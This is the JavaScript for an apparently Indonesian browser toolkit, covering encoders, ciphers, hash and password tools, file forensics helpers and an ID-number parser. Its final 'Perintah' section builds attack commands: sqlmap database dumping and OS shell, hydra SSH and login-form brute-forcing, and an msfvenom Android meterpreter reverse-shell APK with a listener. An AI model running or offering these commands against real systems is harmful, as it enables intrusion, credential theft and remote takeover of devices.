(function(){
var T=[],G=null,now=null;
window.__GUDANG=T;
function A(c,n,d,f,o,fl){T.push({c:c,n:n,d:d,f:f,o:o,fl:!!fl})}
window.__A=A;
var TE=new TextEncoder(),TD=new TextDecoder();
function u8(s){return TE.encode(s)}
function b64e(s){return btoa(String.fromCharCode.apply(null,u8(s)))}
function b64d(s){return TD.decode(new Uint8Array(atob(s.replace(/\s/g,'')).split('').map(function(c){return c.charCodeAt(0)})))}
var B32='ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
function b32e(s){var b=u8(s),o='',bits=0,val=0;
  for(var i=0;i<b.length;i++){val=(val<<8)|b[i];bits+=8;
    while(bits>=5){o+=B32[(val>>>(bits-5))&31];bits-=5}}
  if(bits>0)o+=B32[(val<<(5-bits))&31];
  while(o.length%8)o+='=';return o}
function b32d(s){s=s.replace(/=+$/,'').toUpperCase();var bits=0,val=0,out=[];
  for(var i=0;i<s.length;i++){var x=B32.indexOf(s[i]);if(x<0)continue;val=(val<<5)|x;bits+=5;
    if(bits>=8){out.push((val>>>(bits-8))&255);bits-=8}}
  return TD.decode(new Uint8Array(out))}
function hexe(s){return Array.from(u8(s)).map(function(b){return ('0'+b.toString(16)).slice(-2)}).join('')}
function hexd(s){var h=s.replace(/[^0-9a-f]/gi,''),a=[];
  for(var i=0;i<h.length;i+=2)a.push(parseInt(h.substr(i,2),16));
  return TD.decode(new Uint8Array(a))}
var MO={A:'.-',B:'-...',C:'-.-.',D:'-..',E:'.',F:'..-.',G:'--.',H:'....',I:'..',J:'.---',K:'-.-',L:'.-..',M:'--',N:'-.',O:'---',P:'.--.',Q:'--.-',R:'.-.',S:'...',T:'-',U:'..-',V:'...-',W:'.--',X:'-..-',Y:'-.--',Z:'--..','0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....','6':'-....','7':'--...','8':'---..','9':'----.'};
var MR={};Object.keys(MO).forEach(function(k){MR[MO[k]]=k});
function sh(s,n){return s.replace(/[a-z]/gi,function(c){var b=c<='Z'?65:97;
  return String.fromCharCode((c.charCodeAt(0)-b+n+26)%26+b)})}

var B58='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
function b58e(s){
  var b=u8(s), d=[0];
  for(var i=0;i<b.length;i++){
    var c=b[i];
    for(var j=0;j<d.length;j++){ c+=d[j]<<8; d[j]=c%58; c=(c/58)|0 }
    while(c){ d.push(c%58); c=(c/58)|0 }
  }
  var o=''; for(var k=d.length-1;k>=0;k--) o+=B58[d[k]];
  return o
}
A('Encode','Base58','teks → base58',b58e);
A('Encode','Base64','teks → base64',b64e);
A('Encode','Base64 balik','base64 → teks',b64d);
A('Encode','Base32','teks → base32',b32e);
A('Encode','Base32 balik','base32 → teks',b32d);
A('Encode','Hex','teks → hex',hexe);
A('Encode','Hex balik','hex → teks',hexd);
A('Encode','URL','encodeURIComponent',function(s){return encodeURIComponent(s)});
A('Encode','URL balik','decodeURIComponent',function(s){return decodeURIComponent(s)});
A('Encode','ROT13','geser 13',function(s){return sh(s,13)});
A('Encode','Morse','teks → morse',function(s){return s.toUpperCase().split('').map(function(c){return MO[c]||(c===' '?'/':c)}).join(' ')});
A('Encode','Morse balik','morse → teks',function(s){return s.trim().split(/\s+/).map(function(c){return c==='/'?' ':(MR[c]||'?')}).join('')});
A('Encode','Biner','byte → 8 bit',function(s){return Array.from(u8(s)).map(function(b){return ('00000000'+b.toString(2)).slice(-8)}).join(' ')});
A('Encode','A1Z26','huruf → 1-26',function(s){return s.toUpperCase().split('').map(function(c){var n=c.charCodeAt(0)-64;return n>0&&n<27?n:c}).join('-')});
})();
(function(){
var T=window.__GUDANG,A=window.__A,TE=new TextEncoder(),TD=new TextDecoder();
function u8(s){return TE.encode(s)}
function sh(s,n){return s.replace(/[a-z]/gi,function(c){var b=c<='Z'?65:97;
  return String.fromCharCode((c.charCodeAt(0)-b+n+26)%26+b)})}
var CT=(function(){var t=[],c,n,k;for(n=0;n<256;n++){c=n;for(k=0;k<8;k++)c=c&1?0xEDB88320^(c>>>1):c>>>1;t[n]=c>>>0}return t})();
function crc32(s){var b=u8(s),c=0xFFFFFFFF;for(var i=0;i<b.length;i++)c=CT[(c^b[i])&255]^(c>>>8);return ((c^0xFFFFFFFF)>>>0).toString(16).padStart(8,'0').toUpperCase()}
async function dig(al,s){var b=await crypto.subtle.digest(al,u8(s));
  return Array.from(new Uint8Array(b)).map(function(x){return ('0'+x.toString(16)).slice(-2)}).join('')}
function md5(s){
  function rl(x,c){return (x<<c)|(x>>>(32-c))}
  var b=u8(s),l=b.length*8,ln=Math.ceil((l+65)/512)*64,m=new Uint8Array(ln);
  m.set(b);m[b.length]=0x80;
  for(var i=0;i<8;i++)m[ln-1-i]=(Math.floor(l/Math.pow(2,8*i)))&255;
  var h0=0x67452301,h1=0xefcdab89,h2=0x98badcfe,h3=0x10325476,K=[],S=[7,12,17,22,5,9,14,20,4,11,16,23,6,10,15,21];
  for(var k=0;k<64;k++)K[k]=Math.floor(Math.abs(Math.sin(k+1))*4294967296);
  for(var o=0;o<ln;o+=64){
    var M=[];for(var j=0;j<16;j++)M[j]=m[o+4*j]|(m[o+4*j+1]<<8)|(m[o+4*j+2]<<16)|(m[o+4*j+3]<<24);
    var a=h0,b2=h1,c=h2,d=h3;
    for(var q=0;q<64;q++){
      var f,g;
      if(q<16){f=(b2&c)|(~b2&d);g=q}
      else if(q<32){f=(d&b2)|(~d&c);g=(5*q+1)%16}
      else if(q<48){f=b2^c^d;g=(3*q+5)%16}
      else{f=c^(b2|~d);g=(7*q)%16}
      var t=d;d=c;c=b2;
      b2=(b2+rl((a+f+K[q]+M[g])|0,S[(q>>4)*4+(q%4)])|0)|0;a=t;
    }
    h0=(h0+a)|0;h1=(h1+b2)|0;h2=(h2+c)|0;h3=(h3+d)|0;
  }
  return [h0,h1,h2,h3].map(function(x){return [0,8,16,24].map(function(s2){
    return ((x>>>s2)&255).toString(16).padStart(2,'0')}).join('')}).join('')}
window.__MD5=md5;
function ent(s){if(!s)return 'kosong';var f={},n=s.length;
  for(var i=0;i<n;i++)f[s[i]]=(f[s[i]]||0)+1;
  var h=0;for(var c in f){var p=f[c]/n;h-=p*Math.log2(p)}
  return 'entropi: '+h.toFixed(3)+' bit/char · total '+(h*n).toFixed(1)+' bit'}

A('Sandi','Caesar bruteforce','26 geseran',function(s){var o=[];
  for(var n=1;n<26;n++)o.push(String(n).padStart(2,'0')+': '+sh(s,-n));return o.join('\n')});
A('Sandi','Vigenère','kunci huruf',function(s,k){k=(k||'kunci').toUpperCase().replace(/[^A-Z]/g,'');
  if(!k)return 'kunci kosong';var j=0;
  return s.replace(/[a-z]/gi,function(c){var b=c<='Z'?65:97,g=k.charCodeAt(j%k.length)-65;j++;
    return String.fromCharCode((c.charCodeAt(0)-b+g)%26+b)})},{l:'Kunci',d:'kunci'});
A('Sandi','XOR','kunci byte',function(s,k){if(!k)return 'kunci kosong';
  var b=u8(s),o=[];for(var i=0;i<b.length;i++)o.push(b[i]^k.charCodeAt(i%k.length));
  return o.map(function(x){return ('0'+x.toString(16)).slice(-2)}).join(' ')},{l:'Kunci',d:'kunci'});
A('Sandi','Atbash','A↔Z',function(s){return s.replace(/[a-z]/gi,function(c){var b=c<='Z'?65:97;
  return String.fromCharCode(b+25-(c.charCodeAt(0)-b))})});
A('Sandi','Bacon','5 bit a/b',function(s){return s.toUpperCase().replace(/[^A-Z]/g,'').split('').map(function(c){
  return (c.charCodeAt(0)-65).toString(2).padStart(5,'0').replace(/0/g,'a').replace(/1/g,'b')}).join(' ')});

A('Hash','MD5','md5 hex',function(s){return md5(s)});
A('Hash','SHA-1','sha1 hex',function(s){return dig('SHA-1',s)});
A('Hash','SHA-256','sha256 hex',function(s){return dig('SHA-256',s)});
A('Hash','SHA-512','sha512 hex',function(s){return dig('SHA-512',s)});
A('Hash','SHA-384','sha384 hex',function(s){return dig('SHA-384',s)});
A('Hash','HMAC-SHA256','kunci hmac',async function(s,k){if(!k)return 'kunci kosong';
  var key=await crypto.subtle.importKey('raw',u8(k),{name:'HMAC',hash:'SHA-256'},false,['sign']);
  var g=await crypto.subtle.sign('HMAC',key,u8(s));
  return Array.from(new Uint8Array(g)).map(function(x){return ('0'+x.toString(16)).slice(-2)}).join('')},{l:'Kunci',d:'kunci'});
A('Hash','CRC32','crc32 hex',function(s){return crc32(s)});
A('Hash','Pengenal hash','tebak algoritma',function(s){
  var h=s.trim(),n=h.length;
  if(!/^[0-9a-f]+$/i.test(h))return 'bukan heksadesimal';
  var p=[];if(n===32)p.push('MD5 / NTLM');if(n===40)p.push('SHA-1 / RIPEMD-160');
  if(n===56)p.push('SHA-224');if(n===64)p.push('SHA-256 / Keccak-256');
  if(n===96)p.push('SHA-384');if(n===128)p.push('SHA-512 / Whirlpool');
  return p.length?p.join('\n'):'panjang '+n+' tidak dikenali'});
A('Hash','Entropi','ukur keacakan',function(s){return ent(s)});

A('Sandi kuat','Pembuat sandi','acak',function(s,n){
  var len=parseInt(n||'20',10)||20,set='abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789!@#$%^&*-_=+';
  var a=new Uint32Array(len);crypto.getRandomValues(a);
  var o='';for(var i=0;i<len;i++)o+=set[a[i]%set.length];return o},{l:'Panjang',d:'20'});
A('Sandi kuat','Kekuatan','perkiraan pecah',function(s){
  if(!s)return 'kosong';var set=0;
  if(/[a-z]/.test(s))set+=26;if(/[A-Z]/.test(s))set+=26;
  if(/[0-9]/.test(s))set+=10;if(/[^a-zA-Z0-9]/.test(s))set+=33;
  var bits=s.length*Math.log2(set||1),x=Math.pow(2,bits-1)/1e10;
  function f(v){if(v<60)return v.toFixed(0)+' detik';if(v<3600)return (v/60).toFixed(0)+' menit';
    if(v<86400)return (v/3600).toFixed(1)+' jam';if(v<31557600)return (v/86400).toFixed(0)+' hari';
    return (v/31557600).toExponential(2)+' tahun'}
  return 'entropi '+bits.toFixed(1)+' bit\npecah ±'+f(x)});
A('Sandi kuat','Cek bocor','PwnedPasswords',async function(s){
  if(!s)return 'kosong';var h=(await dig('SHA-1',s)).toUpperCase();
  var r=await fetch('https://api.pwnedpasswords.com/range/'+h.slice(0,5));
  var t=await r.text();
  var hit=t.split('\n').filter(function(l){return l.indexOf(h.slice(5))===0});
  return hit.length?'BOCOR '+hit[0].split(':')[1]+' kali':'belum bocor'});
})();
(function(){
var T=window.__GUDANG,A=window.__A,TE=new TextEncoder(),TD=new TextDecoder();
function u8(s){return TE.encode(s)}
function bf(f){return new Promise(function(res,rej){var r=new FileReader();
  r.onload=function(){res(new Uint8Array(r.result))};r.onerror=rej;r.readAsArrayBuffer(f)})}
function md5b(b){return window.__MD5(Array.from(b).map(function(x){return String.fromCharCode(x)}).join(''))}
var MG=[[0x89,'50','4E','47','PNG'],[0xFF,0xD8,'FF','JPEG'],[0x47,0x49,0x46,'GIF'],[0x50,0x4B,'ZIP/JAR'],
  [0x25,0x50,0x44,0x46,'PDF'],[0x7F,0x45,0x4C,0x46,'ELF'],[0x4D,0x5A,'EXE'],[0x1F,0x8B,'GZIP'],[0x42,0x4D,'BMP']];

A('Berkas','Hex dump','16 byte/baris',async function(s,f){
  var b=await bf(f),o=[];
  for(var i=0;i<Math.min(b.length,4096);i+=16){
    var row=Array.from(b.slice(i,i+16));
    o.push(i.toString(16).padStart(8,'0')+'  '+row.map(function(x){return ('0'+x.toString(16)).slice(-2)}).join(' ').padEnd(47)+'  '+
      row.map(function(x){return x>=32&&x<127?String.fromCharCode(x):'.'}).join(''));
  }
  return o.join('\n')},null,true);
A('Berkas','Ambil teks','karakter ≥4',async function(s,f){
  var b=await bf(f),o=[],c='';
  for(var i=0;i<Math.min(b.length,262144);i++){
    var x=b[i];
    if(x>=32&&x<127)c+=String.fromCharCode(x);else{if(c.length>=4)o.push(c);c=''}
  }
  if(c.length>=4)o.push(c);
  return o.slice(0,300).join('\n')||'tidak ada'},null,true);
A('Berkas','Tebak jenis','byte tanda tangan',async function(s,f){
  var b=await bf(f),ket='tidak dikenal';
  for(var i=0;i<MG.length;i++){
    var m=MG[i],ok=true;
    for(var j=0;j<m.length-1;j++){
      var want=typeof m[j]==='string'?parseInt(m[j],16):m[j];
      if(b[j]!==want)ok=false;
    }
    if(ok){ket=m[m.length-1];break}
  }
  return 'jenis: '+ket+'\nukuran: '+b.length},null,true);
A('Berkas','EXIF JPEG','tag APP1',async function(s,f){
  var b=await bf(f);
  if(b[0]!==0xFF||b[1]!==0xD8)return 'bukan JPEG';
  var o=[],i=2;
  while(i<b.length-4){
    if(b[i]!==0xFF){i++;continue}
    var mk=b[i+1],len=(b[i+2]<<8)|b[i+3];
    if(mk===0xE1){
      var seg=TD.decode(b.slice(i+4,i+4+Math.min(len,4000))),re=/[\x20-\x7E]{6,}/g,m;
      while((m=re.exec(seg))!==null)o.push(m[0]);
      break;
    }
    i+=2+len;
  }
  return o.length?o.slice(0,50).join('\n'):'tidak ada teks EXIF'},null,true);
A('Berkas','Semua hash','md5..sha512',async function(s,f){
  var b=await bf(f),o=['MD5    '+md5b(b)];
  for(var i=0;i<3;i++){
    var al=['SHA-1','SHA-256','SHA-512'][i];
    var d=await crypto.subtle.digest(al,b);
    o.push(al.padEnd(6)+' '+Array.from(new Uint8Array(d)).map(function(x){return ('0'+x.toString(16)).slice(-2)}).join(''));
  }
  return o.join('\n')},null,true);
A('Berkas','Entropi berkas','deteksi terenkripsi',async function(s,f){
  var b=await bf(f),c=new Array(256).fill(0),n=Math.min(b.length,262144);
  for(var i=0;i<n;i++)c[b[i]]++;
  var h=0;for(var k=0;k<256;k++)if(c[k]){var p=c[k]/n;h-=p*Math.log2(p)}
  return 'entropi '+h.toFixed(4)+' bit/byte\n'+(h>7.5?'sangat tinggi — terenkripsi/terkompresi':h>6?'tinggi':'rendah')},null,true);

A('Teks','Rapikan JSON','format/galat',function(s){
  try{return JSON.stringify(JSON.parse(s),null,2)}catch(e){return 'JSON salah: '+e.message}});
A('Teks','Bandingkan baris','nomori baris',function(s){
  return s.split('\n').map(function(l,i){return (i+1).toString().padStart(3,'0')+' | '+l}).join('\n')});
A('Teks','Hitung kata','kata/huruf/baris',function(s){
  return 'kata '+(s.match(/\S+/g)||[]).length+'\nhuruf '+s.length+'\nbaris '+s.split('\n').length});
A('Teks','Balik teks','urutan dibalik',function(s){return s.split('').reverse().join('')});
A('Teks','Rapikan spasi','spasi ganda → satu',function(s){return s.replace(/[ \t]+/g,' ').replace(/\n{3,}/g,'\n\n').trim()});
A('Teks','Ubah besar kecil','BESAR/kecil/Judul',function(s){
  return 'BESAR '+s.toUpperCase()+'\nkecil '+s.toLowerCase()});

A('Forensik','Waktu epoch','epoch↔tanggal',function(s){
  var t=parseInt(s.trim(),10);
  if(!isNaN(t)&&String(t).length>=9){
    var ms=t<1e12?t*1000:t;
    return 'UTC '+new Date(ms).toISOString()+'\nLokal '+new Date(ms).toLocaleString('id-ID');
  }
  var d=new Date(s.trim());
  return isNaN(d)?'masukkan epoch/tanggal':'epoch '+Math.floor(d.getTime()/1000)});
A('Forensik','Cron baca','urai 5 kolom',function(s){
  var f=s.trim().split(/\s+/);
  if(f.length<5)return 'butuh 5 kolom';
  var nm=['menit','jam','tanggal','bulan','hari'];
  return f.map(function(x,i){return nm[i]+': '+(x==='*'?'setiap':x)}).join('\n')});
A('Forensik','Luhn kartu','sah/tidak',function(s){
  var n=s.replace(/\D/g,'');
  if(n.length<12)return 'terlalu pendek';
  var sum=0,alt=false;
  for(var i=n.length-1;i>=0;i--){var d=+n[i];if(alt){d*=2;if(d>9)d-=9}sum+=d;alt=!alt}
  var j=n[0]==='4'?'Visa':/^5[1-5]/.test(n)?'Mastercard':/^3[47]/.test(n)?'Amex':'tidak dikenal';
  return (sum%10===0?'SAH':'TIDAK SAH')+' · '+j+' · '+n.length+' digit'});
A('Forensik','Bedah NIK','provinsi/lahir/gender',function(s){
  var n=s.replace(/\D/g,'');
  if(n.length!==16)return 'NIK harus 16 digit';
  var t=+n.slice(6,8),lk=t>40,bl=+n.slice(8,10),th=+n.slice(10,12);
  return 'provinsi '+n.slice(0,2)+'\nlahir '+(lk?t-40:t)+'-'+bl+'-'+(th>25?1900+th:2000+th)+'\ngender '+(lk?'laki-laki':'perempuan')});

A('Perintah','sqlmap','susun perintah',function(s,n){
  return 'sqlmap -u "'+(s.trim()||'URL')+'" --batch --level='+(n||'3')+' --risk=2 --dbs\n\ntabel: … --dump-all\nshell: … --os-shell'},{l:'Level',d:'3'});
A('Perintah','hydra','susun perintah',function(s,n){
  return 'hydra -L user.txt -P pass.txt '+(n||'ssh')+'://'+(s.trim()||'TARGET')+'\n\nhttp: hydra -l admin -P pass.txt HOST http-post-form "/login:u=^USER^&p=^PASS^:F=Gagal"'},{l:'Layanan',d:'ssh'});
A('Perintah','msfvenom','payload+pendengar',function(s,n){
  var ip=s.trim()||'IP',p=n||'4444';
  return 'android:\nmsfvenom -p android/meterpreter/reverse_tcp LHOST='+ip+' LPORT='+p+' -o app.apk\n\npendengar:\nmsfconsole -q -x "use multi/handler; set LHOST '+ip+'; set LPORT '+p+'; run"'},{l:'Port',d:'4444'});
})();
(function(){
var T=window.__GUDANG||[],G=document.getElementById('gGrid');
if(!G)return;
var now=null,cats=[];
T.forEach(function(t){if(cats.indexOf(t.c)<0)cats.push(t.c)});
cats.forEach(function(c){
  var h=document.createElement('div');h.className='gcat';h.textContent=c.toUpperCase();G.appendChild(h);
  T.filter(function(t){return t.c===c}).forEach(function(t){
    var d=document.createElement('div');d.className='gcard';
    var b=document.createElement('b');b.textContent=t.n;
    var i=document.createElement('i');i.textContent=t.d;
    d.appendChild(b);d.appendChild(i);d.onclick=function(){buka(t)};G.appendChild(d);
  });
});
function el(i){return document.getElementById(i)}
function buka(t){
  now=t;
  el('gPanel').hidden=false;
  el('gTitle').textContent=t.n;el('gDesc').textContent=t.d;el('gOut').textContent='—';
  var w=el('gOptWrap');w.innerHTML='';
  if(t.o){
    var i=document.createElement('input');i.id='gOpt';i.placeholder=t.o.d||'';i.value=t.o.d||'';
    w.appendChild(i);
    var l=document.createElement('div');l.className='note';l.textContent=t.o.l||'';w.appendChild(l);
  }
  el('gFileWrap').hidden=!t.fl;
  el('gIn').style.display=t.fl?'none':'';
  el('gIn').value='';
  el('gPanel').scrollIntoView({behavior:'smooth',block:'start'});
}
el('gClose').onclick=function(){el('gPanel').hidden=true};
el('gCopy').onclick=function(){
  var o=el('gOut').textContent;if(o==='—')return;
  navigator.clipboard.writeText(o);this.textContent='Tersalin';
  var b=this;setTimeout(function(){b.textContent='Salin hasil'},1200);
};
el('gRun').onclick=async function(){
  if(!now)return;
  var out=el('gOut');out.textContent='…';
  try{
    var o=el('gOpt'),v=now.o?(o?o.value:''):'';
    var fs=el('gFile');
    if(now.fl&&(!fs.files||!fs.files[0])){out.textContent='pilih berkas dulu';return}
    var r=now.fl?await now.f('',fs.files[0],v):await now.f(el('gIn').value,v);
    out.textContent=(r===undefined||r===null||r==='')?'(kosong)':String(r);
  }catch(e){out.textContent='galat: '+e.message}
};
var PB='iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
function png(){var s=atob(PB),a=new Uint8Array(s.length);
  for(var i=0;i<s.length;i++)a[i]=s.charCodeAt(i);
  return new File([a],'uji.png',{type:'image/png'})}
var SP={'Base64 balik':'aGFsbyBkdW5pYQ==','Base32 balik':'NBSWY3DP','Hex balik':'68616c6f',
 'URL balik':'a%20b','Morse':'sos','Morse balik':'... --- ...','Biner':'hi','A1Z26':'abc',
 'Pengenal hash':'d41d8cd98f00b204e9800998ecf8427e','Cek bocor':'password',
 'JWT bedah':'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc','Bedah URL':'https://a.id/x?y=1',
 'Bedah header':'Host: a.id','Bedah User-Agent':'Mozilla/5.0 (Linux; Android 13) Chrome/120',
 'Uji regex':'abc123','Kalkulator CIDR':'192.168.1.0/24','Tabel port':'22,80',
 'Rapikan JSON':'{"a":1}','Bandingkan baris':'a\nb','Hitung kata':'satu dua',
 'Waktu epoch':'1700000000','Cron baca':'*/5 * * * *','Luhn kartu':'4111111111111111',
 'Bedah NIK':'3201010101900001','Pembuat sandi':'','Kekuatan':'Abc123!x','Entropi':'halo'};
window.__UJI=async function(){
  var lulus=0,gagal=[];
  for(var i=0;i<T.length;i++){
    var t=T[i],s=SP[t.n]!==undefined?SP[t.n]:'halo dunia';
    try{
      var v=t.o?(t.o.d||'kunci'):'';
      var r=t.fl?await t.f('',png(),v):await t.f(s,v);
      if(r===undefined||r===null||String(r).trim()==='')throw new Error('hasil kosong');
      if(/^(galat|pola kosong)/.test(String(r)))throw new Error(String(r).slice(0,50));
      lulus++;
    }catch(e){gagal.push(t.n+' → '+e.message)}
  }
  return 'LULUS '+lulus+' / '+T.length+(gagal.length?'\n\nGAGAL:\n'+gagal.join('\n'):'\n\ntidak ada galat');
};
document.addEventListener('DOMContentLoaded',function(){
  var b=document.getElementById('gUji');
  if(!b) return;
  b.onclick=async function(){
    var o=document.getElementById('gOut');
    document.getElementById('gPanel').hidden=false;
    document.getElementById('gTitle').textContent='Hasil uji';
    document.getElementById('gDesc').textContent='Seluruh alat dijalankan dengan contoh.';
    o.textContent='menguji…';
    o.textContent=await window.__UJI();
  };
});
if(location.search.indexOf('uji')>=0){
  document.addEventListener('DOMContentLoaded',async function(){
    el('gPanel').hidden=false;el('gTitle').textContent='Uji semua alat';
    el('gOut').textContent='menguji…';
    el('gOut').textContent=await window.__UJI();
  });
}
})();
